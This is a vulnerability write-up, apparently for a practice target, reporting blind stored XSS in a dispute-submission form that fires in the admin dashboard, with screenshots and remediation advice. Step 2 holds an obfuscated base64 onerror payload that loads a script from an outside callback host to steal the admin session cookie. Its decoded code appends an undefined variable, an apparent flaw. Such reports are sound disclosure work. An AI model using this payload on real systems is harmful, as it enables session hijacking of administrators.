## Title
Blind XSS - DisputeDesk Dispute Resolution
<!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile -->

## Description
**Affected URL:** https://disputedesk.pwnedbox.site/
<!-- Explain what the vulnerability is, where it exists, and why it is a security issue. Include the affected URL or endpoint. -->
A blind cross-site scripting (XSS) vulnerability exists in the dispute submission workflow at `https://disputedesk.pwnedbox.site/file.php`. A malicious dispute triggers JavaScript when it appears in the latest cases list at `https://disputedesk.pwnedbox.site/admin/index.php`.
## Steps to Reproduce
<!-- Provide clear, numbered steps so another person can reproduce the issue. Include required requests, parameters, and actions. -->
1. Visit `https://disputedesk.pwnedbox.site/` and click **Start a dispute**.
2. Enter the following payload in the claimant name, reference, **Desired resolution**, and **Evidence summary** fields:

   ```html
   "><img src=x id=dmFyIGE9ZG9jdW1lbnQuY3JlYXRlRWxlbWVudCgic2NyaXB0Iik7YS5zcmM9Imh0dHBzOi8veHNzLnJlcG9ydC9jL3NhdHlhYnJhdGFiZWhlcmE2MDE2NSI7ZG9jdW1lbnQuYm9keS5hcHBlbmRDaGlsZChoKTs&#61; onerror=eval(atob(this.id))>
   ```

3. Complete the remaining required fields and submit the dispute.
4. Sign in at `https://disputedesk.pwnedbox.site/admin/login.php` and open the admin dashboard.
5. Check the XSS reporting dashboard for a callback from `https://disputedesk.pwnedbox.site/admin/index.php`. The callback details include the JavaScript-readable `PHPSESSID` cookie.
## POC (Proof of Concept)
<!-- Add screenshots, HTTP requests/responses, payloads, or videos that demonstrate the vulnerability. -->
1. DisputeDesk homepage with the dispute submission button.

<img width="1920" height="974" alt="1" src="https://github.com/user-attachments/assets/758ac183-365c-4356-ad39-9a9e2ffe243d" />

2. Dispute form containing the payload in submitted fields.

<img width="1920" height="966" alt="2" src="https://github.com/user-attachments/assets/cd081f0d-47ff-4637-b872-3ac2e73b6eec" />

3. Case creation confirmation and reference number.

<img width="1920" height="967" alt="3" src="https://github.com/user-attachments/assets/4ad4ae40-fbcd-4027-9cf2-6d79cfb0ebae" />

4. Case tracking page displaying the submitted information.

<img width="1920" height="967" alt="4" src="https://github.com/user-attachments/assets/7ce185cf-2797-4086-8417-68916e6a221a" />

5. Admin sign-in page.

<img width="1920" height="968" alt="5" src="https://github.com/user-attachments/assets/7257d650-6277-42a7-a1da-e303fcb7d216" />

6. Admin dashboard showing the submitted case.

<img width="1920" height="971" alt="6" src="https://github.com/user-attachments/assets/08366639-4b16-4f1f-ae60-7e7d881d0e32" />

7. XSS reporting dashboard showing a callback from the admin dashboard.

<img width="1920" height="967" alt="7" src="https://github.com/user-attachments/assets/e16ea224-0405-4e5d-b43f-a7156a543864" />

8. Callback details showing the affected URL and captured session cookie.

<img width="1920" height="971" alt="8" src="https://github.com/user-attachments/assets/5c075e99-592c-4f97-9c11-91a175fd93ba" />

## Impact
<!-- Explain what an attacker could achieve, who could be affected, and the realistic security consequences. -->
An attacker can execute JavaScript in an administrator's browser when the dispute appears on the dashboard. The script can access and transmit the JavaScript-readable session cookie.
## Remediation
<!-- Suggest specific steps to fix the vulnerability. Include secure coding practices or configuration changes where appropriate. -->
1. Apply context-aware output encoding to dispute data in admin views.
2. Render untrusted input as text rather than HTML.
3. Set session cookies with `HttpOnly`, `Secure`, and an appropriate `SameSite` attribute.
4. Implement a restrictive Content Security Policy to limit script execution.
